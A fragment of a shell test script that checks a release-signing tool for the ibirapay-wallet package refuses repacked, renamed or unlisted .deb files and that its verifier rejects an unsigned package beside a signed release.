t=$T/tm-gz; rm -rf "$t" "$T/dt-gz"; mkdir -p "$T/dt-gz"; dpkg-deb -R "$T/reldeb/$DEB" "$t"; dpkg-deb --root-owner-group -Zgzip -b "$t" "$T/dt-gz/$DEB" >/dev/null
run 1 "byte a byte" "the same package compressed with gzip is refused (bytes differ from package-deb.sh)" dosign "$T/k1" "$T/s1" "$T/dt-gz/$DEB"
t=$T/tm-touch; rm -rf "$t" "$T/dt-touch"; mkdir -p "$T/dt-touch"; dpkg-deb -R "$T/reldeb/$DEB" "$t"; touch -d '2001-01-01' "$t/opt/ibirapay-wallet/ibirapay_wallet"; dpkg-deb --root-owner-group -Zxz -b "$t" "$T/dt-touch/$DEB" >/dev/null
run 1 "byte a byte" "the same package with another file time is refused" dosign "$T/k1" "$T/s1" "$T/dt-touch/$DEB"
mkdir -p "$T/dn"; cp "$T/reldeb/$DEB" "$T/dn/evil.deb"
run 1 "" "a .deb with a name outside the release pattern is not signed" dosign "$T/k1" "$T/s1" "$T/dn/evil.deb"
cp "$T/reldeb/$DEB" "$T/dn/$DEB"; (cd "$T/dn" && sha256sum "$DEB" evil.deb >SHA256SUMS)
run 1 "que não é o tarball nem o .deb do release" "SHA256SUMS listing a stray .deb name is not signed" dosign "$T/k1" "$T/s1" "$T/dn/SHA256SUMS"
cp -r "$T/d1" "$T/d2"; echo x >"$T/d2/ibirapay-wallet_9.9.9_amd64.deb"
run 1 "fora do SHA256SUMS assinado" "an unsigned .deb next to a signed release is refused by the verifier" "$verify" "$T/d2" "$T/s1"
echo "PASSOU"
